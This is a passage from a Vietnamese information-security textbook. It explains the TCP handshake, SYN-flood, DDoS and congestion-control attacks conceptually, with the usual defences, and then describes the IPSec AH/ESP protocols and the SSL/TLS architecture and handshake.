Để khởi tạo liên kết đường ống này, một phiên làm viêc trên TCP sẽ được tạo ra bởi thủ tục bắt tay ba bước (3-way handsake), được minh họa qua hình vẽ 8.2. Thứ nhất, bên phát tin (Client) sẽ gửi đến bên nhận (Server) một gói tin có chức năng phát tín hiệu chào hỏi, gọi là gói tin SYN (bit cờ SYN của khối header được đặt). Gói tin này vừa báo danh và xin kết nối, vừa đề xuất một số thông số cho kết nối. Nếu chấp nhận kết nối, bên nhận (Server) sẽ gửi một phản hồi đồng ý, là gói tin loại SYN-ACK, và cũng đồng thời cho biết các thông số kết nối nó chấp nhận (thượng lượng giữa 2 bên). Nếu bên Client đồng ý với đề xuất thương lượng, thì phát gọi tin ACK, chính thức mở ra mối liên kết giữa 2 bên. Theo qui định chung của TCP, sự phản hồi ghi nhận cũng được thể hiện qua cung cách đánh số của các gói tin: một phản hồi ghi nhận sẽ kèm theo với số thứ tự của gói tin mà nó đang chờ đợi để nhận tiếp (tức là ghi nhận gói tin có số thứ tự ngay trước).
Hình 8.2: Bắt tay 3 bước trong TCP
Trong hình vẽ 8.2 ở bên, có thể thấy: số thứ tự (Seq= sequence number) của gói tin SYN là x; khi nhận được nó, bên
Server phản hồi bằng gói tin syn-ack, xác nhận đã nhận được gói tin số thứ tự x và đang chờ nhận gọi số x+1; gói tin phản hồi này có số thứ tự là y, do đó gói phản hồi ack của Client cũng xác nhân và báo đang chờ nhận gói y+1 kế tiếp.


![is-textbook trang 159](../assets/is-textbook/p0159.webp)


## Trang 160
<a id="p160"></a>

Cơ sở An toàn Thông tin – 2014
159 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Giao thức TCP được thiết kế từ thưở sơ khai của Internet, nên có thể nói theo tiêu chuẩn bây giờ là “ngây thơ” về an toàn thông tin. Bên server không hề kiểm tra xác thực bên client, tức là kiểm tra tính chân thật của sự tồn tại của Client cùng với danh tính của nó, mà máy móc đồng ý phục vụ, nếu tài nguyên còn đủ cho phép. Vì vậy đã tạo điều kiện cho kẻ địch có thể tấn công bằng cách “bắn phá” bên server bằng một dòng thác gói SYN. Các gói SYN gửi đến với số lượng cực lớn (có thể đạt đến hàng nghìn hay chục nghìn gói trong một giây) và đều có địa chỉ nguồn giả mạo. Vì vậy sự phản hồi của máy server sẽ chỉ đến những cái tai điếc (thực ra là đến các máy khác trên mạng không liên quan, và vì thế sẽ không hiểu và lọc bỏ các gói tin phản hồi syn ack này), còn bản thân địa chỉ nguồn tấn công thì đã được che giấu và rất khó phát hiện.
Cụ thể hơn, khi nhân một gói tin SYN, máy chủ Server sẽ máy móc kiểm tra tài nguyên và nếu còn đủ sẽ mở ngay một vùng bộ nhớ gọi là TCB (Tranmission Control
Block), để đón chờ dữ liệu gửi tới, lưu tạm và xử lý. Trong thời gian chờ đợi thủ tục bắt tay ba bước chính thức kết thúc, vùng nhớ này vẫn luôn khóa lại để chờ, chỉ được giải phóng tới khi đạt đến thời gian chờ tới hạn (timeout) của một thủ tục bắt tay không thành công; trong khoảng thời gian chờ đợi gói ACK, máy server vẫn kiên nhẫn cách quãng phát lại một số gói SYN-ACK theo qui định của giao thức. Thời gian chờ này là khá lâu, tới 511 giây (đề phòng đáp ứng các tình huống xấu khi giao thông mật độ cao, có khả năng nhiều gói tin không tới đích kịp thời do tắc ngẽn), vì vậy TCB đã bị khóa lại không sử dụng trong một thời gian dài, gây tốn phí tài nguyên đáng kể.
Để đảm bảo máy chủ không bị cạn kiệt tài nguyên bộ nhớ do tình trạng mở TCB nhiều quá mức, các hệ thống máy chủ thường đặt ngưỡng số lượng TCB tối đa được mở và chờ đợi kết thúc bắt tay, chẳng hạn MAX-TCB-NO = 1024. Nếu kẻ địch tạo được một dòng thác SYN (SYN flood) với một tốc độ đủ cao đến mức, trong khoảng thời gian timeout qui định nói trên, số gói SYN đến Server là nhiều hơn cả ngưỡng
MAX-TCB-NO, thì máy chủ có thể tự bảo vệ bằng cách từ chối không phục vụ các lời mời kết nối liên lạc tiếp theo (SYN), tức là bắt đầu từ chối dịch vụ đối với mọi liên kết tiếp theo, kể cả từ phía kẻ tấn công cũng như các khách hàng chân chính bình thường.
Như vậy máy chủ đã bắt đầu đi vào trạng thái DOS (từ chối dịch vụ), tức là kẻ tấn công đã bắt đầu thành công.
Ở một góc độ khác, có những hệ thống máy chủ vận dụng một chiến thuật linh hoạt hơn, tức là khi đã đạt ngưỡng mở TCB thì không từ chối SYN mới đến mà chỉ đóng và giải phóng TCB đã chờ lâu nhất, để nhường chỗ phục vụ gói SYN mới. Tuy nhiên nếu dòng thác SYN đến quá lớn, việc giải phóng không chờ đời SYN cũ để phục vụ SYN mới sẽ diễn ra càng nhiều, càng liên tục, thời gian chờ đợi thực tế ngày càng thu hẹp lại, đến mức thậm chí không đủ để phục vụ một liên kết bình thường với một máy khách hàng chân chính. Tình trạng bão hòa này mới thực sự là phong tỏa thành công, máy chủ không hề còn khả năng xử lý các dịch vụ thông thường. Tuy nhiên để đảm bảo thành công mức độ này, kẻ tấn công sẽ phải tạo một dòng thác lớn hơn rất rất


## Trang 161
<a id="p161"></a>

Cơ sở An toàn Thông tin – 2014
160 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội nhiều so với tình huống nói trước đó (khi máy chủ chỉ sử dụng chiến thuật từ chối SYN mới chứ không không hủy bỏ TCB cũ chưa tới hạn).
Để đảm bảo có một dòng thác lớn, lại tạo cơ chế che giấu cho mình, kẻ tấn công nham hiểm thường tổ chức tấn công theo kiểu phân tán (DDoS: Distributed DOS), bằng cách huấn luyện một lượng khá lớn các máy tính tay sai, bị điều khiển một cách vô thức, đồng loạt bắn phá máy chủ. Cơ chế huấn luyện tay sai thường được tổ chức thông qua việc tạo sâu độc, phát tán dần trên mạng, từ đó lén lút chiếm điều khiển bộ phận ở nhiều máy chủ. Sâu độc khi lan đến mỗi máy chủ, thì chủ động chạy lén lút, chiếm thời gian sử dụng CPU rất ít, nên khó bị phát hiện. Tận dùng thời gian thực hiện, sâu độc tìm cách mở rộng lan truyền sang các máy chủ lân cận (có kết nối trực tiếp với máy chủ nó đang cư trú lén), tiếp tục mở rộng tập máy chủ bị huấn luyến thành tay sai vô thức (vì lén lút khéo léo, nên quản lý hệ thống khó phát hiện được). Khi nhận tín hiệu phát động tấn công từ kẻ chủ mưu tấn công, toàn bộ các may tay sai sẽ đồng loạt cùng phát các luồng gói SYN đến máy chủ nạn nhân, tạo nên một dòng thác SYN cực lớn.
8.2.3. Một số giải pháp cho tấn công DOS trên TCP
Tấn công DOS là một dạng tấn công hết sức nguy hiểm, đến này vẫn chưa có biện pháp phòng vệ và trùy tìm kẻ tấn công thực sự chắc chắn thành công. Tấn công bằng dòng thác SYN đến giao thức TCP chính là dạng điển hình và phổ biến nhất của tấn công DOS. Ở đây chúng ta sẽ chỉ làm quen với một số giải pháp đơn giản, cơ bản.
- Tối ưu hóa cấu hình máy chủ. Đây là một biện pháp đương nhiên phải làm để có thể tăng sức đề kháng của máy chủ, tận dụng tối đa khả năng của nó. Cụ thể, ta có thể giảm thời gian tới hạn (timeout) để chờ phản hồi ACK từ Client xuống còn 10 giây (trước kia 511); tăng kích thước dòng đợi, tức số lượng TCB cùng mở cùng lúc; tháo bỏ các dịch vụ không thực sự hoạt động để huy động tập trung tài nguyên và làm giảm bề mặt tấn công.
- Hợp tác đồng bộ các router trên toàn mạng Internet. Các mạng con thành phần của Internet có thể liên hiệp và giúp đỡ nhau bằng việc cùng thực hiện một chính sách: yêu cầu các router trên vùng biên (diện tiếp xúc giữa các mạng con) giám sát các gói tin đi từ trong mạng nội hạt ra phía ngoài (các mạng con khác), và lọc bỏ nhũng gói tin có vấn đề, tức là các gói tin không có địa chủ nguồn xuất phát từ mạng nội hạt. Nhớ rằng những gói tin tấn công bao giờ cũng mang địa chỉ nguồn giả mạo, thường là ngẫu nhiên (không đời nào kẻ địch để lộ vị trí của mình, dù là địa chỉ mạng con của nó). Chính sách này có tên là Ingress Filtering, mặc dù trên lý thuyết sẽ rất lợi hại, tuy nhiên rất khó cài đặt thành công trên thực tế do khó có khả năng thực hiện được việc phối hợp liên hiệp của toàn bộ router của Internet.
- Tổ chức cài đặt firewall (bức tường lửa) trên đường các gói tin đến với máy chủ. Khi SYN đến firewall sẽ nhận rồi chuyển tiếp cho server, sau đó sẽ tạo và gửi
ACK giả cho server để hoàn thành bắt tay, nhưng nếu sau khi đợi đủ lâu để khẳng


## Trang 162
<a id="p162"></a>

Cơ sở An toàn Thông tin – 2014
161 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội định không có ACK thật sự từ Client tới, firewall sẽ gửi gói RST đến server đến đóng kết nối và giải phóng tài nguyên.
- Chủ động giám sát. Giám sát giao thông của TCP trong mạng cục bộ và tìm cách phát hiện các kết nối trái phép, do đó có thể gửi các gói RST để đóng các kết nối trái phép này.
8.2.4. Tấn công vào điều khiển tắc nghẽn TCP
Ở đây ta sẽ thảo luận về cơ chế điều khiển chống tắc nghẽn của TCP và một hình thức tấn công có thể xảy ra. Mục đích của việc điều khiển chống tắc nghẽn là đảm bảo để máy nguồn gửi tin không phát tin với tốc độ quá lớn, làm chật giải thông
(bandwidth), dẫn tới tắc nghẽn cục bộ. Máy gửi cần phải thăm dò để tìm tốc độ phát tin thích hợp. Nó sẽ bắt đầu phát với một tốc độ thấp và tăng dần lên, trong khi đó theo dõi kích thước cửa sổ chưa ghi nhận dựa vào các gói tin phản hồi ACK nhận về. Khi kích thước cửa sổ chưa ghi nhận (số gói tin đã phát đi mà chưa được phản hồi tốt) vượt một ngưỡng đặt ra nào đó, tốc độ gửi tin sẽ phải điều chỉnh thấp đi.
Nguyên tắc của việc dò tìm tốc độ thích hợp này là tăng cộng giảm nhân
(Additive Increase Multiplicative Decrease - AIMD), ngụ ý là việc tăng dần tốc độ (với xuất phát thấp) sẽ theo cấp số cộng, còn khi đã phát hiện điểm bão hòa thì cần giảm thật nhanh, tức là giảm theo cấp số nhân (chẳng hạn giảm theo kiểu chia đôi liên tục).
Có giảm nhanh như vậy mới có khả năng tránh được tắc ngẽn. Khi đảm bảo kiểm soát được tốc độ dưới mức gây tắc ngẽn, hệ thống có thể lặp lại việc tăng dần tốc độ để tìm tốc độ tối ưu.
Hình 8.3: Mình họa nguyên lý điều khiển tránh tắc nghẽn AIMD


![is-textbook trang 162](../assets/is-textbook/p0162.webp)


## Trang 163
<a id="p163"></a>

Cơ sở An toàn Thông tin – 2014
162 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Một chiến thuật tấn công lợi hại có thể khai thác điểm yếu của cơ chế điều khiển trên như sau. Kẻ địch có mục đích phong tỏa giao thông khiến cho máy nạn nhân không thể liên lạc, truyền gửi tin với bên ngoài một cách thông suốt. Trong giai đoạn tăng dần tốc độ, kẻ địch sẽ đột ngột tạo một luồng phát tin mạnh cùng đồng thời với thời điểm máy nạn nhân đang gần ngưỡng tối ưu. Cơ chế điều khiển tránh nghẽn sẽ bắt buộc máy nạn nhân phải giảm sâu tốc độ đột ngột, thậm chí sau đó phải phát lại nhiều do mất mát vì tắc ngẽn. Kẻ địch cũng đột ngột “im lặng” để máy nạn nhân lại dần tăng tốc độ đến ngưỡng tối ưu, và sau đó lại lặp lại kịch bản đột ngột phát mạng để tạo xung đột tắc nghẽn. Như vậy kênh liên lạc của máy nạn nhân sẽ liên tục bị đứt quãng, thiếu ổn định, làm việc nhiều mà hiệu quả kém (phát lại nhiều, đến đích ít).
8.3 BẢO MẬT TRUYỀN TIN TẦNG IP: GIẢI PHÁP IPSEC
IPSEC là một bộ giao thức phục vụ cho an ninh tầng IP thông qua cơ chế tác động lên các gói tin tầng IP để đảm bảo 3 mục tiêu: 1) Xác thực và toàn vẹn của thông tin; 2) Bảo mật và 3) Bảo vệ chống lại tấn công phát lại. Cơ chế cài đặt ở tầng IP làm cho việc sử dụng họ giao thức này trong suốt đối với tầng ứng dụng. Đây là một giải pháp tổng quát chung cho cộng đồng sử dụng Internet, được xây dựng bởi nhóm làm việc chuyên trách (IETF IPSEC Working Group).
IPSEC là bộ ba giao thức chính sau, cung cấp những dịch vụ thành phần
- Giao thức trao chuyển khóa IKE (Internet key exchange): chịu trách nhiệm khởi tạo cái gọi là liên kết an toàn (security association - SA), tức là một nhóm các thông tin điều khiển và tham số để sử dụng cho các thuật toán an toàn bảo mật cho cho liên kết, trong đó có các khóa sử dụng cho thuât toán mật mã và xác thực.
- Giao thức xác thức AH (Authentication Header): chỉ cung cấp cơ chế xác thực và bảo vệ tính toàn vẹn của gói tin, không đảm bảo tính bảo mật
- Giao thức đóng gói an toàn ESP (Encapsulating Security Payload): có 2 mức, mức cơ bản chỉ cung cấp dịch vụ bảo mật và mức nâng cao cung cấp toàn bộ tính bảo mật, xác thực và nguyên vẹn (tức là bao gồm cả các chức năng của AH).
Việc chia thành các thành phần dịch vụ tạo cơ hội cho khách hàng sử dụng có sử lựa chọn mềm dẻo, không bắt buộc phải sử dụng đầy đủ các tính năng vì chi phí có thể cao hơn và xử lý thông tin chậm hơn.
Cả hai giao thức AH và ESP này có thể hoạt động trong hai chế độ khác nhau:
- Chế độ giao vận (transport mode): dữ liệu từ tầng trên (TCP/UDP) được “bao bọc” theo một nghĩa nào đó (để đảm bảo xác thực và/hoặc bí mật) nhưng khối điều khiển IP header thì vẫn để nguyên. Cụ thể với ESP, toàn bộ dữ liệu truyền tải (IP payload) ngoại trừ IP header sẽ được mật mã và có thể được xác thực (tùy vào mức lựa chọn). Còn với AH, thì dữ liệu truyền tải và một phần được lựa chọn của IP header sẽ được xác thực


## Trang 164
<a id="p164"></a>

Cơ sở An toàn Thông tin – 2014
163 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
- Chế độ “đường hầm” (tunnel mode): toàn bộ dữ liệu, kể cả IP header, được bao bọc lại và một IP header mới được chèn thêm vào để chuyển tiếp trên mỗi chặng
(giữa 2 router cùng hệ thống được cài IPSEC). Như vậy với ESP, toàn bộ gói tin IP gốc (kể cả IP header) sẽ được mật mã và có thể được xác thực. Còn với AH, việc xác thực được thực hiện trên toàn bộ gói tin IP gốc và một phần được lựa chọn của
IP header mới thêm vào để chuyển tiếp trên mỗi chặng.
IPSEC có thể được sử dụng để bảo vệ các đường truyền dữ liệu giữa một cặp 2 máy (địa chỉ IP) tức là host-to-host, hoặc là giữa một cặp cổng an toàn (security gateways) tức là network-to-network, hoặc giữa một cổng và một máy tức là network- to-host.
8.3.1. Mối liên kết an toàn (security association)
Mối liên kết an toàn, gọi tắt là SA (security association), là cơ sở để xây dựng các chức năng an toàn bảo mật cho tầng IP. SA chẳng qua là một tập các lựa chon các giao thức mật mã cơ bản (về mật mã khóa đối xứng, mật mã khóa công khai, hàm băm, chữ ký điện tử …) và các tham số của chúng, nhằm đảm bảo cho các xử lý về mật mã và xác thực cho dòng thông tin truyền trên một chiều xác định (giữa hai máy xác định).
Một máy tính chủ (host) có thể có cùng lúc nhiều SA để liên kết với nhiều máy khác, vì thế để xác định một SA duy nhất thì cần có chỉ số SPI (Security Parameter Index) và địa chỉ IP của máy đích của liên kết này.
Thông thường trong một đường trao đổi hai chiều giữa hai máy, các dòng truyền tin được đảm bảo an toàn bởi một cặp SA.
8.3.2. Giao thức AH (Authentication Header)
Giao thức này cung cấp khả năng đảm bảo tính toàn vẹn và xác thực cho các gói tin IP, dựa trên mã kiểm tra xác thực (MAC), cụ thể là lược đồ HMAC với các hệ hàm băm MD5 và SHA1. AH cũng đưa ra cơ chế chống tấn công phát lại (số thứ tự).
Hình vẽ 8.4: Cấu trúc AH header


![is-textbook trang 164](../assets/is-textbook/p0164.webp)


## Trang 165
<a id="p165"></a>

Cơ sở An toàn Thông tin – 2014
164 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Cấu trúc cụ thể của phần header điểu khiển trong AH được mô tả qua hình 8.4, trong đó có các trường mang chỉ số mối liên kết an toàn (SPI) và số thứ tự (sequence number) như đã nói. Đặc biệt mã kiểm tra thông điệp sẽ chiếm 6 byte của trường
Authentication Data. Trường số thứ tự chiếm 32 bit, nên có giá trị tối đa là 232-1. Khi một SA mới được khởi tạo, trường số thứ này có giá trị 0, và sau đó các gói tin sẽ sử dụng các giá trị tiếp theo. Nếu số thứ tự tối đa 232-1 được sử dụng thì liên kết SA sẽ phải khởi tạo lại, tức là các thông số điều khiển cần thượng lượng lại và các khóa mới được tạo ra. Số thứ tự lại được đưa về giá trị 0. Cơ chế đảm bảo cho việc số thứ tự không thể lặp lại trên cùng một SA và qua đó phát hiện được tấn công phát lại.
Hình 8.5 mô tả cấu trúc cụ thể của gói tin trong các chế độ giao vận và đường hầm. Qua hình vẽ có thể thấy rõ ràng trong chế độ giao vận, phần điều khiển (header) chỉ tác động lên thông tin từ tầng TCP chuyển xuống, bao gồm dữ liệu ứng dụng và điều khiển của TCP, trong khi đó trong chế độ đường hầm, phần điều khiển sẽ tác động lên của phần header của gói tin gốc. Ngoài ra trong chế độ đường hầm, vì toàn bộ gói tin gốc đã bị bao bọc (coi như một hàng hóa thuần để chuyển gửi), một header mới sẽ được sinh ra chèn thêm vào để dùng cho việc chuyển tiếp giữa các trạm trung gian, tức là các router trên đường truyền, có cài đặt bộ IPSEC này.
(a) Chế độ giao vận (transport mode)
(b) Chế độ đường hầm (tunnel mode)
Hình vẽ 8.5: Cấu trúc gói tin trong AH
8.3.3 Giao thức đóng gói an toàn ESP
Như đã biết giao thức ESP cung cấp dịch vụ cơ bản là bảo mật và nếu lựa chọn, sẽ có thể cung cấp cả tính năng xác thực và toàn vẹn dữ liệu. Cấu trúc của gói tin được thể hiện trong hình vẽ 8.6. Phần thông tin được xác thực bao chứa phần thông tin bảo mật (không chứ phần chỉ số SPI và số thứ tự gói tin). Như với AH, trường
Authentication Data chứa mã kiểm tra xác thực.


![is-textbook trang 165](../assets/is-textbook/p0165.webp)


## Trang 166
<a id="p166"></a>

Cơ sở An toàn Thông tin – 2014
165 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Hình vẽ 8.6: Cấu trúc ESP header
Các thuật toán mật mã khóa đối xứng có thể lựa chọn cho ESP là 3DES,
Blowfish, CAST, IDEA và 3IDEA. Các chế độ giao vận và đường hầm với ESP được thể hiện cụ thể qua hình vẽ 8.7. Với chế độ giao vận, dữ liệu điều khiển được tách thành 2 phần, gọi là ESP header, chèn vào ngay sau phần IP header gốc, và ESP xác thực, chèn vào ở cuối gói tin. Trong khi ESP header điều khiển phần dữ liệu bị mã hóa, tức toàn bộ thông tin gửi từ tầng TCP, ESP xác thực chứa mã kiểm tra cho toàn bộ, kể cả thông tin tầng trên và chính ESP header. Chế độ đường hầm đưa cả phần header gói tin gốc vào phạm trù dữ liệu (tức là bị mật mã và có thể được xác thực nếu có yêu cầu).
Header mới được sinh ra và chèn thêm vào để đảm bảo chuyển tiếp giữa các mốc trung gian.
(a) Chế độ giao vận
(b) Chế độ đường hầm


![is-textbook trang 166](../assets/is-textbook/p0166.webp)


## Trang 167
<a id="p167"></a>

Cơ sở An toàn Thông tin – 2014
166 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Hình vẽ 8.7: Cấu trúc gói tin trong ESP
8.4 BẢO MẬT TẦNG TCP: HỌ GIAO THỨC SSL/TLS
Bộ giao thức TLS (Transport Layer Security) là một giải pháp bảo mật phổ biến hàng đầu trên Internet. Ban đầu nó có tên là SSL (Secure Socket Layer), được khai sinh vào khoảng đầu thập kỷ 90 và phát triển như một sản phẩm của hãng Netscape
Communications5; sau đó hãng này từ bỏ quyền sở hưu và đóng góp cho cộng đồng chung. Từ năm 1996, sản phẩm này được ủy nhiệm tiếp tục phát triển bởi một nhóm làm việc chuyên trách của IETF (Internet Engineering Task Force), cơ quan quốc tế phi chính phủ phụ trách về khởi thảo các chuẩn chung cho Internet.
TLS 1.0 ra đời chính thức vào năm 1999. Mặc dù đổi tên, TLS 1.0 không khác bao nhiêu so với SSL 3.0. Sự khác biệt này thậm chí còn nhỏ hơn so với sự khác biệt của SSL 2.0 và 3.0.
Như tên gọi ban đầu, giải pháp này nhằm hướng đến việc thiết lập những kênh giao tiếp an toàn và bảo mật giữa 2 tiến trình (process trên 2 máy). Bản thân khái niệm socket được đặt ra để mô tả một mối liên kết phiên làm việc giữa 2 tiến trình trên 2 máy (thông qua 2 cổng xác định, tức là TCP port). Về cơ bản, bộ giao thức cung cấp các tính năng như sau:
- Bảo mật: sử dụng các thuật toán mật mã đối xứng phổ biến DES, 3DES, RC2,
RC4, IDEA
- Toàn vẹn dữ liệu: Sử dụng mã kiểm tra xác thực (MAC) với các hàm băm MD5,
SHA1
- Trao chuyển khóa: sử dụng thuật toán khóa công khai (Diffie-Hellman và nâng cao)
8.4.1 Kiến trúc và các khái niệm cơ bản
TLS có thủ tục bắt tay chặt chẽ, cung cấp khả năng thương lượng giữa 2 bên để lựa chọn thuật toán cụ thể cho các giao dịch thiết lập khóa, truyền tin bảo mật và xác thực. Khác với IPSEC, cơ chế làm việc của TLS/SSL dựa trên giả thiết kênh truyền đã được đảm bảo liên lạc tin cậy (có thể coi như một dòng chảy liên tục của các gói tin, đúng thứ tự), nên nó được xây dựng ngay phía trên tầng TCP. Qua đó nó cung cấp dịch vụ an toàn bảo mật cho các giao thức làm việc ở tầng phiên và ứng dụng mà điển hình là HTTPS (kêt nối trình duyệt an toàn theo chuẩn HTML). SSL ban đầu đã là một sản
5 Hãng Netscape cho ra đời dòng sản phẩm Netscape Navigator/Communicator từng nổi tiếng và thống trị thị trường trình duyệt trước khi Microsoft phát triển Internet Explorer và cung cấp như một thành phần miễn phí trong hệ điều hành Windows. Mặc dù Microsoft bị phạt nặng ở Mỹ (vi phạm luật cạnh tranh công bằng), nhưng nó đã dần chiếm lĩnh hoàn toàn thị trường trình duyệt, đẩy Netscape vào thua lỗ và bị bán cho AOL (American
Online).


## Trang 168
<a id="p168"></a>

Cơ sở An toàn Thông tin – 2014
167 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội phẩm mã nguồn mở và có nhiều bộ cài đặt khác nhau, điển hình là bộ SSLeay đã ra đời từ 2 thập kỷ trước (www.openssl.org).
Hình vẽ 8.8: Họ giao thúc SSL với kiến trúc ngăn xếp
Về mặt kiến trúc, TLS/SSL thường được mô tả dưới dạng một chồng xếp của các giao thức (protocol stack), nằm ngay phía trên TCP (trong mô hình tham chiếu
TCP/IP). Bản thân các giao thức con của nó được tổ chức thành 2 lớp con (sublayer).
Bên tầng con dưới là giao thức SSL Record Protocol, coi như một “engine” (guồng máy làm việc), với nhiệm vụ xử lý mã hóa tất cả các thông tin dữ liệu từ bên trên giao xuống. Bên trên nó chính là các giao thức con làm nhiệm vụ quản lý điều khiển và
“ngoại giao thương lượng” (SSL handshake/Change CipherSpec/Alert protocols) và các giao thức khai thác ứng dụng như HTTPS. Hình vẽ 8.8 là một thể hiện hình ảnh cách bố trí này.
Gắn liền với sơ đồ kiến trúc trên là hai khái niệm cơ bản: phiên (session) và kết nối (connection). Phiên được hình thành trên cơ sở một liên kết giữa hai máy, thường được xem như một client và một server, trong một khoảng thời gian nào đó. Các lựa chọn về thuật toán và thông số được thương lượng và xác định thông qua thủ tục bắt tay tạo phiên, tức là giao thức HandShake protocol. Thông qua thủ tục này, các thông số phiên làm việc sẽ được sử dụng chung bởi nhiều kết nối gắn trên phiên làm việc này. Trong khi đó, kết nối là một kênh truyền tin an toàn cụ thể, thường được gắn với hình ảnh socket, tức là một kết nối giữa 2 tiến trình cụ thể trên 2 cổng cụ thể giữa 2 máy client và server đã xác định. Tất nhiên mỗi kết nối được xác định trên một phiên đã thiết lập sẵn.
Ta hãy liệt kê một số những thuộc tính quan trọng của một phiên. Mã phiên
(Session Identifier) được tạo bởi server để đinh danh một phiên tích cực hay có thể tái khởi động (resumable). Chứng chỉ khóa công khai (peer certificate) được tạo theo chuẩn X509. Phương pháp nén dữ liệu (compression method) để xác định thuật toán nén được chọn. Đặc tả mã mật (Cipher Spec) được dùng để chỉ định các thuật toán mật mã đối xứng và hàm băm (bao gồm thông số kích thước). Bản mật chính (Master secret) là một chuỗi 48 byte bí mật chung giữa hai bên client và server, mà dựa vào nó người ta tạo ra các khóa đối xứng chức năng cho các kết nối cụ thể sẽ được tạo ra theo


![is-textbook trang 168](../assets/is-textbook/p0168.webp)


## Trang 169
<a id="p169"></a>

Cơ sở An toàn Thông tin – 2014
168 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội phiên này. Có thể tái khởi động (Is resumable) là một thuộc tính logic cho phép hoặc không việc tái khởi động phiên làm việc để sinh ra những kết nối mới.
Các thuộc tính riêng của một kết nối cũng khá phong phú bao gồm nhiều khóa đối xứng chức năng (tạo trên cơ sở bản mật chính nói trên), đặc biệt được tạo ra thành nhiều cặp, tức là 2 khóa cùng chức năng nhưng phân biệt cho từng phía. Cụ thể là:
- Biến ngẫu nhiên của Client hay Server (Client/Server random): giá trị ngẫu nhiên được tạo ra để sử dụng vào các thao tác thách thức đáp ứng
(cần cho thuật toán trao chuyển khóa)
- Giá trị mật tạo MAC phía server (Server write MAC secret): một khóa đối xứng chung mà server dùng để tạo mã kiểm tra xác thực còn client sử dụng để đối chứng.
- Giá trị mật tạo MAC phía client (Client write MAC secret): tương tự khóa trên nhưng cho client
- Khóa sinh mã phía server (Server write key): khóa đối xứng để server sinh mã còn client dùng để giải mã nhận được.
- Khóa sinh mã phía client (Client write key): tương tự trên nhưng cho client
- Vec-tơ khởi động (Initilization vecto): dùng cho các chế độ sinh mã, giá trị dùng chung cả 2 bên
- Số thứ tự gói tin (Sequence number): là con đếm được sử dụng bởi cả 2 bên để ngăn chặn tấn công phát lại, đạt giá trị tối đa là 264-1 (kết nối phải khởi động lại nếu đạt đến giá trị này).
8.4.2 Giao thức SSL Record protocol
Giao thức này chịu trách nhiệm xử lý thông tin mà tầng ứng dụng chuyển xuống, mật mã và đóng gói để chuyển tiếp xuống tầng IP. Các thao tác xử lý mà nó thực hiện là phân rã dữ liệu từ tầng ứng dụng thành các gói có kích thước phù hợp (fragment), nén dữ liệu để giảm kích thước rồi tạo ra mã xác thực để gửi kèm. Sau đó dữ liệu được mã hóa và chèn thêm khối thông tin điều khiển của tầng này trước khi gửi xuống tầng kế tiếp để truyền đi. Các chức năng xử lý này được minh họa rõ qua hình 8.9.


## Trang 170
<a id="p170"></a>

Cơ sở An toàn Thông tin – 2014
169 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Hình vẽ 8.9: Quá trình xử lý dữ liệu của giao thức SSL Record protocol
Lưu ý rằng quá trình xử lý này sử dụng nhiều thuật toán (nén dữ liệu, tạo mã kiểm tra xác thực bằng hàm băm, sinh mã bằng thuật toán khóa đối xứng) mà các lựa chọn thuật toán cụ thể và thông số đã được xác định thông qua các giao thức của tầng con phía trên mà ta sẽ đề cập sau đây.
8.4.3 Giao thức bắt tay Handshake protocol
Như đã nói trên, giao thức này cung cấp cơ sở để hai bên bắt tay thương lượng và lựa chọn gói giải pháp cụ thể để truyền tin bảo mật (cipher spec), bao gồm:
- Thuật toán mật mã đối xứng
- Phương pháp xác lập khóa đối xứng (thuật toán trao chuyển khóa)
- Thuật toán hàm băm
Bên cạnh đó giao thức này cho phép hai bên thiết lập bản mật chính (master secret), để từ đó tạo ra các khóa chức năng cho từng kết nối mới sau nay. Giao thức cung cấp tùy chọn để hai bên client và server có thể tiến hành xác thực lẫn nhau (sử dụng chứng chỉ).


![is-textbook trang 170](../assets/is-textbook/p0170.webp)


## Trang 171
<a id="p171"></a>

Cơ sở An toàn Thông tin – 2014
170 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Hình 8.10: Quá trình trao đổi thông điệp trong thủ tục bắt tay
(Phần tô xám là các thông điệp tùy chọn)
Một cuộc giao dịch bắt tay có thể chia thành 4 pha như sau (hình 8.10). Trong pha thứ nhất, gồm 2 thông điệp chào hỏi và trao đổi thông tini là client_hello và server_hello, hai bên cũng nhau thương lượng các khả năng và chế độ an toàn, bao gồm các thông số như số phiên bản, mã phiên, đặc tả mật mã (các thuật toán mật mã), phương pháp nén và các giá trị ngẫu nhiên (nhãn thời gian và 28 byte ngẫu nhiên).
Trong pha thứ hai, bao gồm tối đa 4 thông điệp gửi từ phía server, với ba thông điệp đầu là tùy chọn và 1 thông điệp cuối là tín hiệu kết thúc phần chào hỏi của server
(server_hello_done). Trong 3 thông điệp tùy chọn nói trên, server có thể gửi sang chứng chỉ khóa của nó, thông tin cho thủ tục trao chuyển khóa và yêu cầu xem chứng chỉ của client. Tương ứng với các thông điệp tùy chọn nói trên, ở pha thứ ba, client sẽ


![is-textbook trang 171](../assets/is-textbook/p0171.webp)


## Trang 172
<a id="p172"></a>

Cơ sở An toàn Thông tin – 2014
171 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội trả lời bằng 3 thông điệp (cũng tùy chọn phù hợp với phía server) bao gồm việc chuyển chứng chỉ của client, thông tin cho thủ tục trao chuyển khóa và kết quả xác thực khóa server đã gửi. Pha 4 là pha kết thúc của cuộc bắt tay, nhưng bản thân nó cũng có thể tiến hành độc lập như một giao thức độc lập với tên gọi là giao thức thay đổi đặc tả mật mã (Change CipherSpec protocol). Client gửi cho server thông điệp chính thức để thiết lập đặc tả và thông số thuật toán mật mã và xử lý mới, đồng thời server sẽ gửi lại các thông tin đặc tả mà nó chấp nhận sử dụng. Tín hiệu kết thúc (finished) sẽ được gửi đi từ cả hai bên để kết thúc cuộc bắt tay và xác nhân các đặc tả thuật toán sẽ sử dụng.
Chú ý rằng cách tổ chức này cho phép giao thức thay đổi đặc tả mật mã
